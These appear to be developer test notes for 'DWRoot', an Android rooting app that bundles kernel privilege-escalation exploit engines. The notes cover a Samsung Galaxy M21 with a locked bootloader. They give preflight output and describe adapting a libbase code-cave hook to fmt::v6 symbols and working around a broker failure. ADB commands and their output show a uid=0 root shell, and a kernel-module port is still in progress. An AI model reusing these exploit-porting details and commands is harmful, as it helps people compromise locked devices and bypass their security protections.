# Test notes

## Reference device (connected over ADB)

| Property | Value |
| --- | --- |
| Model | Samsung SM-M215F (Galaxy M21, `m21`) |
| Android | 11 (API 30), build `RP1A.200720.012.M215FXXU2BUG2`, patch 2021-06-01 |
| Kernel | `4.14.113-21183318` (Exynos 9611, arm64) |
| Page size | 4096 |
| Bootloader | locked (`ro.boot.flash.locked=1`, verifiedbootstate green) |
| SELinux | Enforcing |
| Installed root manager | `me.weishu.kernelsu` (KernelSU manager present; no active root) |

### Kernel configuration observed

- `CONFIG_XFRM=y`, `CONFIG_XFRM_ALGO=y`, `CONFIG_XFRM_USER=y`, `CONFIG_INET_ESP=y`
- `CONFIG_SECURITY_SELINUX=y`, `CONFIG_SECURITY_SELINUX_DEVELOP=y`
- **No `CONFIG_TLS`** (DirtyWrap impossible on this kernel)
- `/proc/sys/net/ipv4/tcp_available_ulp` is empty; no `tls` in `/proc/modules`

### Preflight result in DWRoot

```
[  --   ] DF DirtyFrag: kernel < 5.10 not supported by DF chain (4.14.113-21183318)
[  --   ] DW DirtyWrap: kTLS (tls module / TCP_ULP tls) not available
[  --   ] GL GhostLock: no exact-kernel GhostLock profile for 4.14.113-21183318
[ READY ] DC DirtyClone: vulnerable kernel range (4.14.113-21183318), libbase present
```

`Auto` therefore selects DirtyClone on this device.

## DirtyClone on Android 11 / libbase 254056 bytes

1. **Upstream `dc` v0.1** fails before writing anything:

   ```
   dc: hook entry at 0x12e64: 0xd10183ff
   dc: libbase hook is original; installing relay on port 31337
   dc: no suitable cold cave in /system/lib64/libbase.so for 1208-byte relay
   ```

   Upstream's `CAVE_SYMBOLS` only lists `fmt::v7` symbols (Android 14+ libbase).
   This device's libbase bundles `fmt::v6`; the only ≥1208-byte functions
   on non-hook pages are `fmt::v6::internal::fallback_format<double>`
   (`0x1abac`, size 2396 → 1288-byte page-aligned cave at `0x1b000`) and
   `format_float<double>` (`0x19ed4`, size 2828).

   After adding the `fmt2v6` symbols to `CAVE_SYMBOLS`, `dc` resolves:

   ```
   dc: cave _ZN3fmt2v68internal15fallback_formatIdEEvT_RNS1_6bufferIcEERi off=0x1b000 va=0x1b000 size=1288
   dc: hook off=0x12e64 va=0x12e64 cave off=0x1b000 va=0x1b000 payload=1208
   ```

2. **SA broker fails on Samsung Android 11 shell domain**:

   ```
   dc: sa broker failed: no DC_SA response
   ```

   Running `app_process` as uid 2000 on this firmware aborts/fails
   (`Error changing dalvik-cache ownership: Permission denied`; when launched
   with `ActivityThread.systemMain`, binder transaction failure and
   `DeadSystemException`), so the embedded `SaBroker` cannot create the
   `IpSecManager` SA from `adb shell`.

3. **Fix in DWRoot**: the APK creates the AES-GCM ESP-in-UDP SA in its own
   process (`DirtyCloneEngine`) and passes `DC_SA_PORT`, `DC_SA_SPI`,
   `DC_SA_SENDER` to `libdcengine.so`, whose `sa_start()` then skips the
   app_process broker.

### App test (verified on device)

- Installed the full 16 MB APK (all engines packaged). After the device was
  unlocked, **Auto** selected **DirtyClone** and the exploit completed with
  `rc=0`.
- Verified root from the app and independently over ADB by running the
  shipped engine against the init-installed daemon:

  ```
  $ adb push libdcengine.so /data/local/tmp/dcengine
  $ adb shell /data/local/tmp/dcengine -C -c 'id; cat /sys/fs/selinux/enforce; uname -a'
  uid=0(root) gid=0(root) groups=0(root),1015(sdcard_rw),2000(shell),3009(readproc),9997(everybody) context=u:r:shell:s0
  1
  Linux localhost 4.14.113-21183318 #1 SMP PREEMPT Mon Jul 26 14:19:54 KST 2021 aarch64
  ```

  A root-only write to `/data/local/tmp/dwroot-proof` via the same channel
  also succeeded.
- **SELinux stayed Enforcing** (`/sys/fs/selinux/enforce` = `1`,
  `getenforce` = `Enforcing`) even with the Permissive checkbox enabled
  (`-z`). DirtyClone's optional enforce write does not take effect on this
  Samsung kernel; the root shell is uid 0 in `u:r:shell:s0` under Enforcing.
- Preflight SELinux display fixed: `android.os.SELinux.isSELinuxEnforced()`
  returns `false` from the app sandbox when the policy denies reading
  `/sys/fs/selinux/enforce`, which misreported "Permissive" on this device.
  The app now shows the raw file value or `unknown (sandbox cannot read
  enforce)`.

## GhostLock engine smoke test

The LSPrivilege native engine (`engines/gl/lsprivilege`, built by upstream for
API 35) runs on this Android 11 device:

```
[!] no entrypoint: pass --lsprivilege-app-call or --load-prebuilt-profile <bin>
```

No GhostLock profile matches `4.14.113-21183318`, so the backend is correctly
reported unavailable here.

## Developer note: Samsung "Load average" / adb state

The device was very busy (load average ~20) during testing. Reboot restores
any page-cache patch; DirtyClone refuses before triggering init if its
verification of the libbase hole/cave fails.

## Non-GKI DirtyFrag port (SM-M215F)

- A first attempt tapped Launch Root with DirtyFrag before the guard rename and
  returned "already hooked (/dev/df exists), skipping": Samsung's 4.14 kernel
  has its own `/dev/df` device node. The DF guard was renamed to `/dev/dfg`
  and the APK rebuilt with the non-GKI inputs (`engines/df/ko/dfroot-nongki-4.14.113-21183318.ko`,
  `assets/nongki/4.14.113-21183318/kernelsu.ko`).
- Hardware re-test of DirtyFrag + `kernelsu.ko` loading is pending.
